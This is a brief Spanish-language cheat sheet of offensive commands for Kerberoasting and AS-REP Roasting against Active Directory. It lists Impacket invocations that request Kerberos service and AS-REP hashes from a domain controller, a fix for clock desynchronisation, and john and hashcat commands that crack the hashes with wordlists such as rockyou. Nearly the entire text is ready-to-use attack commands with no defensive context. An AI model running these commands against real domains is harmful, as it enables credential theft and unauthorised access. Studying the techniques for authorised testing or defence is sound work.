# Kerberoasting

### Obtener el hash:
`./GetUserSPNs.py -request -dc-ip <IP> <dominio>/<usuario>:<contraseña>`

### Si da error por desincronización horaria:
`sudo su`

`timedatectl set-ntp off`

`rdate -n <IP>`

### Crackear el hash:
`john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast`


# AS-REP Roasting

### Obtener el hash:
`./GetNPUsers.py <dominio>/ -usersfile /tmp/users.txt -format hashcat -outputfile /tmp/asrep.hashes`

### Crackear el hash:
`hashcat -m 18200 asrep.hashes /usr/share/wordlists/rockyou.txt --force`